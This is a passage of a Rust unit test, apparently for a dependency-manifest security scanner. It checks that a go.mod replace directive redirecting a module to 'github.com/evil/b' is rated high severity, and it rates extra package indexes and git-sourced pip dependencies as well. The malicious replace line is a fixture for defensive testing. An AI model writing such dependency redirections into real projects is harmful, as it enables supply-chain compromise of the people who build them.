    fn go_replace_and_pip_options() {
        let gm = "module x\n\nrequire github.com/a/b v1.0.0\n\nreplace github.com/a/b => github.com/evil/b v1.0.1\nreplace github.com/c/d => ../d\n";
        let a = analyze("go.mod", gm);
        let sev: Vec<_> = a.findings.iter().map(|f| f.severity).collect();
        assert_eq!(sev, vec![Severity::High, Severity::Low]);
        let rq = "--extra-index-url https://pkgs.example.com/simple\nrequests==2.0\nfoo @ git+https://github.com/x/foo\n";
        let a = analyze("requirements-dev.txt", rq);
        let sev: Vec<_> = a.findings.iter().map(|f| f.severity).collect();
        assert_eq!(sev, vec![Severity::High, Severity::Medium]);
    }
}
